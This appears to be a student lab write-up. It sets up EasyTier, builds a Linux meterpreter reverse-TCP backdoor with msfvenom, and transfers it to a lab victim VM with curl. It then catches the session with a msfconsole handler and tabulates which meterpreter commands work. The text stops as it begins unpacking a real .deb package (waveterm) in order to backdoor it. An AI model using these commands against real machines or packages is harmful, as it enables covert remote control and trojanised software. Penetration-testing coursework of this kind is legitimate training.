# Prep Setting up EasyTier

**Download from the EasyTier Github releases page 

Download this zip file onto your Linux VM 
https://github.com/EasyTier/EasyTier/releases/download/v2.7.0/easytier-linux-x86_64-v2.7.0.zip

Unzip: 
```
cd ~/Downloads
unzip easytier-linux-x86_64-v2.7.0.zip
```
Move needed files to correct directory: 
```
sudo mkdir -p /opt/easytier
sudo mv easytier-core easytier-cli /opt/easytier
```
Get your service file from: https://tinyurl.com/vk3daf49 

Copy it to systemd: 
```
cp ~/Downloads/first.last-easytier.service /etc/systemd/system/easytier.service
```
Reload systemd and start Easytier: 
```
sudo systemctl daemon-reload
sudo systemctl enable easytier.service
sudo systemctl start easytier.service
sudo systemctl status easytier.service
```
Verify Easytier works: 
```
sudo /opt/easytier/easytier-cli peer
```
Expected output: 


You should now be able to SSH to your machine

<img width="987" height="227" alt="image" src="https://github.com/user-attachments/assets/ecc7a3ce-cbdf-4d66-a891-35b2cb955322" />

---

# Task 1 Backdoor an application 

Creating the package, on our linux box we are going to use MSF venom 

```
# The Windows lab used -f exe. On Linux, use -f elf.
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=C2_PORT -f elf -o backdoor
```
- I will be using 12443

<img width="1036" height="172" alt="image" src="https://github.com/user-attachments/assets/2b2982a2-954a-4dec-9eae-bb3f322e6513" />


**Now you can start up your python server and transfer it to your SSH VM**

```
python3 -m uploadserver 8000
```

### Then SSH into your victim VM 
```
ssh bthomas@192.169.77.50
```

### Now we need to curl over our backdoor msfvenom that we created 

```
curl http://192.168.77.60:8000/~/Desktop -o backdoor
```
<img width="817" height="90" alt="image" src="https://github.com/user-attachments/assets/880bdaa1-0421-49a5-964e-3060deac393a" />
<img width="772" height="185" alt="image" src="https://github.com/user-attachments/assets/dea90a9f-21cc-43f1-b5d0-f309efddf5ef" />

### Now run the msfvenom backdoor while we have a Meterpreter session up and running waiting to catch it
```
msfconsole -q 
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST 192.168.77.60
set LPORT 12443
exploit -j 
```
<img width="810" height="281" alt="image" src="https://github.com/user-attachments/assets/1e44490b-6c45-48f5-91b1-eb8902ee548e" />

### Then on our victim we are going to run backdoor to create a session 

<img width="842" height="255" alt="image" src="https://github.com/user-attachments/assets/7fe10ded-1c7b-4251-b323-8025b98aebfe" />

## Command Cross Over 

Enter your Meterpreter 
```
sessions -i 1
```

|Meterpreter Command| Worked in Linux? (Y/N)| Notes|
|-|-|-|
|`getuid`|Y|<img width="262" height="43" alt="image" src="https://github.com/user-attachments/assets/6b469f6d-d6d8-43cc-8fde-37c7b6473a19" />|
|`sysinfo`|Y|<img width="352" height="147" alt="image" src="https://github.com/user-attachments/assets/2f2fe9a1-fa6e-4985-bc13-fa4ee052effe" />|
|`getprivis`|N|<img width="810" height="42" alt="image" src="https://github.com/user-attachments/assets/2e4e582b-5970-46e0-8c0c-9e8f49fdfd36" />|
|'ps'|Y|<img width="620" height="322" alt="image" src="https://github.com/user-attachments/assets/8c3b143a-3fbd-4c90-84d0-b1d79fef06db" />|
|-|-|-|
|-|-|-|

# Backdoor a .deb Package 

### First step is to download a `.deb` package, for this lab I will be using `waveterm-linux-amd64-0.14.5.deb`

- You can simply do this by going to there website [.deb download](https://www.waveterm.dev/download)
Specifically look for the `.deb` 

### Once it is downloaded then you can unpack it and open its directory 

```
dpkg-deb -R waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5
cd waveterm-linux-amd64-0.14.5
cd DEBIAN/
ls
```
<img width="771" height="130" alt="image" src="https://github.com/user-attachments/assets/b9cbc3a8-f772-4d9a-862e-10f48ec2175f" />
<img width="685" height="267" alt="image" src="https://github.com/user-attachments/assets/a2cdf5a9-78bd-4d52-af77-aa1522ee09c5" />



